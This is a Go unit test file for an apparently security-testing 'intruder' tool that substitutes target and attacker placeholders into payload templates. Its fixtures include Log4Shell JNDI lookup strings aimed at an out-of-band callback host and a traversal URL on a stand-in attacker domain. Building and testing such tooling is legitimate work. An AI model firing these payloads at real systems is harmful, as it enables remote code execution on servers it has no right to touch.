package intruder

import (
	"strings"
	"testing"
)

func TestResolvePayloadSubstitutesTokens(t *testing.T) {
	v := ResolveVars{
		OASTDomain:    "abc.oast.pro",
		AttackerHost:  "evil.canary.test",
		TargetScheme:  "https",
		TargetHost:    "app.target.com:8443",
		TargetDomain:  "app.target.com",
		TargetPort:    "8443",
		TargetPath:    "/api/v1/users",
		TargetEmail:   "victim@target.com",
		TargetOrg:     "target",
		Param:         "redirect_uri",
		BaseValue:     "/home",
		Canary:        "canary1234",
		SessionCookie: "session=xyz",
		Username:      "tester",
		Password:      "hunter2",
	}
	cases := map[string]string{
		"http://{{OAST}}/x":                "http://abc.oast.pro/x",
		"${jndi:ldap://{{OAST}}/a}":        "${jndi:ldap://abc.oast.pro/a}",
		"https://{{ATTACKER_HOST}}/%2e%2e": "https://evil.canary.test/%2e%2e",
		"{{TARGET}}":                       "https://app.target.com:8443",
		"{{TARGET_HOST}}":                  "app.target.com:8443",
		"{{TARGET_DOMAIN}}":                "app.target.com",
		"{{SCHEME}} {{PORT}} {{PATH}}":     "https 8443 /api/v1/users",
		"{{PARAM}}={{BASE}}":               "redirect_uri=/home",
		"{{CANARY}}":                       "canary1234",
		"{{TARGET_EMAIL}}":                 "victim@target.com",
		"{{ATTACKER_EMAIL}}":               "attacker@evil.canary.test",
		"{{TARGET_ORG}}-internal":          "target-internal",
		"{{SESSION}}":                      "session=xyz",
		"{{USERNAME}}:{{PASSWORD}}":        "tester:hunter2",
		"{{OAST_URL}}":                     "http://abc.oast.pro",
	}
	for in, want := range cases {
		got, unresolved := ResolvePayload(in, v)
		if got != want {
			t.Errorf("ResolvePayload(%q) = %q, want %q", in, got, want)
		}
		if len(unresolved) != 0 {
			t.Errorf("ResolvePayload(%q) unresolved = %v", in, unresolved)
		}
	}
}

func TestResolvePayloadLeavesUnknownTokens(t *testing.T) {
	got, unresolved := ResolvePayload("x{{MISSING}}y", ResolveVars{})
	if got != "x{{MISSING}}y" {
		t.Errorf("unknown token was modified: %q", got)
	}
	if len(unresolved) != 1 || unresolved[0] != "MISSING" {
		t.Errorf("unresolved = %v, want [MISSING]", unresolved)
	}
}

func TestResolvePayloadSkipsWhenOASTMissing(t *testing.T) {
	in := "${jndi:ldap://{{OAST}}/a}"
	got, unresolved := ResolvePayload(in, ResolveVars{})
	if got != in {
		t.Errorf("payload changed without OAST: %q", got)
	}
	if len(unresolved) != 1 || unresolved[0] != "OAST" {
		t.Errorf("unresolved = %v, want [OAST]", unresolved)
	}
}

func TestResolvePayloadPreservesLog4ShellDollarSyntax(t *testing.T) {
	v := ResolveVars{OASTDomain: "abc.oast.pro"}
	in := "${jndi:ldap://{{OAST}}/Basic/Command/Base64/abc}"
	got, _ := ResolvePayload(in, v)
	if !strings.HasPrefix(got, "${jndi:ldap://abc.oast.pro/") {
		t.Errorf("dollar syntax was damaged: %q", got)
	}
}

func TestResolvePayloadRandomLength(t *testing.T) {
	got, _ := ResolvePayload("{{RANDOM:12}}", ResolveVars{})
	if len(got) != 12 {
		t.Errorf("RANDOM:12 produced %d chars: %q", len(got), got)
	}
	got, _ = ResolvePayload("{{RANDOM}}", ResolveVars{})
	if len(got) != 8 {
		t.Errorf("RANDOM default produced %d chars: %q", len(got), got)
	}
}

func TestResolveListSkipsUnresolved(t *testing.T) {
	list := []string{
		"safe",
		"http://{{OAST}}/a",
		"{{ATTACKER_HOST}}/b",
	}
	res := ResolveList(list, ResolveVars{})
	if len(res.Payloads) != 1 || res.Payloads[0] != "safe" {
		t.Errorf("payloads = %v, want [safe]", res.Payloads)
	}
	if res.Skipped != 2 {
		t.Errorf("skipped = %d, want 2", res.Skipped)
	}
	if res.Unresolved["OAST"] != 1 || res.Unresolved["ATTACKER_HOST"] != 1 {
		t.Errorf("unresolved = %v", res.Unresolved)
	}
}

func TestResolveListKeepsAllWhenVarsPresent(t *testing.T) {
	list := []string{"http://{{OAST}}/a", "{{ATTACKER_HOST}}/b"}
	v := ResolveVars{OASTDomain: "abc.oast.pro", AttackerHost: "evil.test"}
	res := ResolveList(list, v)
	if len(res.Payloads) != 2 || res.Skipped != 0 {
		t.Errorf("payloads=%v skipped=%d", res.Payloads, res.Skipped)
	}
}
